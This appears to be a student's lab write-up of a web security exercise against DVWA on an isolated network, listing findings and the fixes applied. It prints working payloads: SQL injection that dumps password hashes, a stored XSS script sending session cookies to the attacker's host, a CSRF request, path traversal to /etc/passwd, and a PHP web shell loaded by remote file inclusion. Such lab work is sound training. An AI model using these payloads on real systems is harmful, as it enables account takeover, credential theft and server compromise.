# Task 3 - Web App Security

Me: Aditya
Target: DVWA 1.9 on Apache 2.4.10 / Debian
Attacker: Kali 192.168.56.101
Target box: 192.168.56.102
Network: VirtualBox host-only, no internet

## Findings

| # | Finding | Severity | Fixed |
|---|---|---|---|
| 1 | SQLi - dumped users | Critical | yes, prepared statements |
| 2 | Stored XSS | High | yes, output encoding |
| 3 | Reflected XSS | Medium | yes, same fix |
| 4 | CSRF password change | High | yes, token |
| 5 | LFI /etc/passwd | High | yes, allow-list |
| 6 | RFI -> www-data shell | Critical | yes, php.ini |
| 7 | No security headers | Medium | yes, apache config |
| 8 | No login lockout | Medium | noted only |

## SQLi

Typed 1 in the User ID box, got admin. Typed a quote, got an SQL error. Concatenated.

1' OR '1'='1
returned every row.

1' UNION SELECT user,password FROM users-- -
dumped users. Admin hash 5f4dcc3b5aa765d61d8327deb882cf99 = password. CrackStation cracked all five in ~2 seconds. MD5 is useless.

sqlmap confirmed boolean-based, error-based and UNION on id. 4814 requests, too slow to dump everything, I already had the hashes.

Fix: PDO prepared statement + filter_input integer check. UNION payload returns nothing after fix.

## Stored XSS

Message field:

<script>new Image().src='http://192.168.56.101/log?c='+document.cookie</script>

Second browser, listener got PHPSESSID, replayed in another profile, logged in as victim. Also did <script>alert(1)</script>.

Fix: htmlspecialchars on output. Retest: renders as text.

## Reflected XSS

/vulnerabilities/xss_r/?name=<script>alert('reflected')</script>

Reflects into the page. Didn't steal cookies here, stored was worse.

## CSRF

HTML img hitting:

/vulnerabilities/csrf/?password_new=owned123&password_conf=owned123&Change=Change

Opened while logged in, password changed.

Fix: per-session token on POST + SameSite cookie.

## LFI

../../../../etc/passwd
read passwd. Tried access.log, log poisoning path to RCE, didn't go all the way.

Fix: allow-list. Retest: traversal returns default page.

## RFI

allow_url_include=On on Low. shell.txt on Kali:

<?php echo shell_exec($_GET['cmd']); ?>

/vulnerabilities/fi/?page=http://192.168.56.101/shell.txt&cmd=id
returned uid=33(www-data). RCE.

Fix: allow_url_include=Off, allow_url_fopen=Off.

## Headers

securityheaders.com grade D. Missing CSP, X-Content-Type-Options, X-Frame-Options, Referrer-Policy, HSTS, Permissions-Policy. curl -I showed Server: Apache/2.4.10 (Debian).

Fix: apache_security_headers.conf. Re-scan grade A.

## No lockout

Burp Intruder, 50 passwords, POST /DVWA/login.php. All 200 same length except one 302 + Set-Cookie -> correct password. Response ~12ms flat.

## Didn't finish / might be wrong

- SSRF not tested, listener was flaky
- Nikto flagged /icons/ directory indexing, probably default apache
- Medium SQLi still works with another payload, only wrote up low
- CSP might break guestbook form, didn't test submit after adding it
- CSRF fix broke form first time (forgot hidden input), that's why csrf_field() exists
